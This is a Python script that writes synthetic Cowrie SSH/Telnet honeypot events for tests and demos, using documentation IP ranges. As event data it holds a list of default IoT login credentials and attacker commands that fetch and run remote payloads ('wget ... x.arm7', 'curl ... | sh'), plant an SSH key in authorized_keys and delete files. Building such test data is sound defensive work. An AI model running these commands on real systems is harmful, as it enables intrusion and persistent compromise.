#!/usr/bin/env python3
"""Generate SYNTHETIC Cowrie events for tests and demos. Not real attack data.

Uses RFC 5737 documentation IP ranges so no real host is ever named.
"""
import json
import random
from datetime import datetime, timedelta, timezone
from pathlib import Path

random.seed(7)
ATTACKERS = [f"198.51.100.{i}" for i in range(10, 22)] + [f"203.0.113.{i}" for i in range(5, 11)]
CREDS = [("root", "root"), ("root", "123456"), ("admin", "admin"), ("root", "vizxv"),
         ("support", "support"), ("root", "12345"), ("guest", "guest"), ("ubnt", "ubnt")]
ACCEPTED = {("admin", "admin"), ("root", "vizxv"), ("support", "support"), ("root", "12345")}
SCRIPTS = [
    ["uname -a", "cat /proc/cpuinfo", "whoami"],
    ["cd /tmp", "wget http://192.0.2.50/bins/x.arm7 -O /tmp/.x", "chmod +x /tmp/.x", "/tmp/.x"],
    ["echo 'ssh-rsa AAAA... key' >> ~/.ssh/authorized_keys", "crontab -l"],
    ["curl -s http://192.0.2.77/m.sh | sh", "rm -rf /tmp/*"],
]

def main(out=Path(__file__).with_name("cowrie_sample.json")):
    t = datetime(2026, 1, 1, tzinfo=timezone.utc)
    lines = []
    for n in range(60):
        ip = random.choice(ATTACKERS)
        sid = f"s{n:04x}"
        proto = random.choice(["ssh", "ssh", "telnet"])
        t += timedelta(minutes=random.randint(1, 90))
        ev = lambda eid, **kw: lines.append({"eventid": eid, "session": sid, "src_ip": ip,
                                             "timestamp": (t + timedelta(seconds=len(lines) % 50)).isoformat(), **kw})
        ev("cowrie.session.connect", protocol=proto, src_port=random.randint(30000, 60000), dst_port=22 if proto == "ssh" else 23)
        if proto == "ssh":
            ev("cowrie.client.version", version="SSH-2.0-libssh_0.9.6")
        logged_in = False
        for _ in range(random.randint(1, 8)):
            u, p = random.choice(CREDS)
            if (u, p) in ACCEPTED:
                ev("cowrie.login.success", username=u, password=p)
                logged_in = True
                break
            ev("cowrie.login.failed", username=u, password=p)
        if logged_in:
            script = random.choice(SCRIPTS)
            for cmd in script:
                ev("cowrie.command.input", input=cmd)
                if cmd.startswith("wget"):
                    ev("cowrie.session.file_download", url=cmd.split()[1], outfile="var/lib/cowrie/downloads/x",
                       shasum="9f2b1c6d0e7a4b3c8d5e6f708192a3b4c5d6e7f8091a2b3c4d5e6f708192a3b4")
        ev("cowrie.session.closed", duration=round(random.uniform(0.5, 40), 1))
    out.write_text("\n".join(json.dumps(l) for l in lines) + "\n")
    print(f"wrote {len(lines)} synthetic events to {out}")

if __name__ == "__main__":
    main()
